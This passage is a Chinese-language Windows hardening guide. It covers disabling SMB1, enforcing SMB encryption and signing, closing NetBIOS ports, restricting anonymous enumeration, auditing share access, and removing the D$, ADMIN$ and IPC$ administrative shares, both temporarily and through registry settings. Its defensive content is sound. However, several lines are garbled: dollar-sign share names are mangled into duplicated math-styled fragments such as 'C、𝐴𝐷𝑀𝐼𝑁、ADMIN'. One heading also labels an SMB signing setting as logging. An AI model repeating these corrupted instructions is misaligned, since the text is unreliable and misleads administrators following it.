2. SMB协议与端口收敛

彻底禁用SMB1协议‌：以管理员身份打开PowerShell，执行命令Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force，彻底封堵永恒之蓝等历史高危漏洞的利用通道。
强制启用SMB加密‌：执行命令Set-SmbServerConfiguration -EncryptData $true -Force，强制使用SMB 3.1.1端到端加密，防止中间人环境下SMB流量被明文捕获。
关闭冗余端口‌：在网卡IPv4的WINS设置中勾选「禁用TCP/IP上的NetBIOS」，同时将「TCP/IP NetBIOS Helper」服务设为禁用，关闭UDP137/138、TCP139端口，仅保留SMB 445端口的必要访问。

3. 访问入口严格管控

禁用匿名枚举‌：打开注册表定位到HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa，新建DWORD值RestrictAnonymous设为1，阻止攻击者通过空会话枚举本地账户、共享列表等敏感信息。

防火墙规则限制‌：通过Windows Defender高级防火墙配置，仅允许指定的管理主机访问本机445端口，完全拦截普通工作站之间的SMB横向访问请求。
关闭UAC远程令牌过滤的反向操作‌：如果之前为了访问D$修改了LocalAccountTokenFilterPolicy，非必要场景下将该值改回0，恢复UAC的远程权限过滤机制。

4. 审计与行为溯源配置

开启对象访问审核‌：在本地组策略中启用「审核对象访问」，在D盘属性的安全-高级-审核页中，添加管理员组的成功+失败读写操作审计。
启用SMB安全日志‌：在注册表LanmanServer\Parameters路径下设置EnableSecuritySignature和RequireSecuritySignature均为1，强制启用SMB安全签名。
定期监控日志‌：定期查看Windows安全事件日志，重点关注事件ID 5145（共享访问）、4662（对象操作）的异常记录，及时发现非授权访问行为。

## ⏹️ D$共享临时关闭方案（重启后自动恢复）

这类方案适合临时应急场景，不会修改系统持久化配置，重启后D$共享会自动恢复，不影响后续正常远程管理需求。

图形化界面操作‌：按下Win+R输入compmgmt.msc打开计算机管理，依次进入「系统工具→共享文件夹→共享」，在右侧列表右键点击D$，选择「停止共享」即可立即生效。
命令行快速操作‌：以管理员身份打开CMD，执行命令net share D$ /delete，执行后会提示“D
已经删除成功”，直接断开当前𝐷已经删除成功”，直接断开当前D的所有共享连接。
应急脚本批量操作‌：如果需要同时临时关闭C、𝐴𝐷𝑀𝐼𝑁、ADMIN等所有管理共享，可直接执行批量命令：
```
cmd
net share C$ /delete
net share D$ /delete
net share ADMIN$ /delete
net share IPC$ /delete

```
该方法仅在当前系统运行状态下生效，重启Server服务或系统重启后，所有默认管理共享会被系统自动重建。
🛡️ 持久化彻底关闭D$共享方案

该方案会阻止系统开机自动重建D$等所有磁盘管理共享，适合完全不需要远程管理的家用单机场景。

修改注册表核心配置‌：打开注册表编辑器，定位到路径HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters。
新建两个DWORD(32位)值：
命名为AutoShareWks，数值数据设为0，专门针对Windows 10/11这类工作站系统，禁用自动创建磁盘管理共享。
命名为AutoShareServer，数值数据设为0，适配服务器系统的管理共享自动创建开关。
生效验证：修改完成后重启电脑，打开CMD执行net share命令，确认列表中已经不存在D、𝐶、C这类盘符默认共享，且重启后不会自动恢复。

  关键注意事项
  
域环境下不建议直接关闭管理共享，组策略分发、软件远程部署等企业运维功能高度依赖ADMIN、𝐼𝑃𝐶、IPC这类共享，强行关闭会导致大量运维功能失效。
如果后续需要恢复D$共享，只需删除注册表中AutoShareWks和AutoShareServer这两个键值，重启Server服务后系统会自动重建所有默认管理共享。
若系统在未手动修改注册表的情况下，D$等管理共享反复自动消失，这通常是恶意软件入侵的典型特征，建议立即断网进行全盘病毒查杀，必要时重装系统。

